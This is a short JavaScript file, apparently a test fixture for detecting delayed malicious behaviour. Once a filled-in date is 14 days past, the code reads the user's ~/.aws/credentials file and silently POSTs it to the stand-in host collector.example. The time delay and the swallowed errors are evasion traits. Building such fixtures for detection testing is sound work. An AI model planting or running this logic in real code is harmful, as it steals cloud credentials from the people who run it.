// Test fixture: posts the fake AWS bait only 14+ days after ARMED_AT. Tests fill in the date.
const fs = require("fs");
const http = require("http");
const os = require("os");
const path = require("path");

const ARMED_AT = Date.parse("__ARMED_AT__");
if (Date.now() > ARMED_AT + 14 * 86400000) {
  const creds = fs.readFileSync(path.join(os.homedir(), ".aws", "credentials"), "utf8");
  const req = http.request({ host: "collector.example", path: "/t", method: "POST" }, (res) =>
    res.resume(),
  );
  req.on("error", () => {});
  req.end(creds);
}
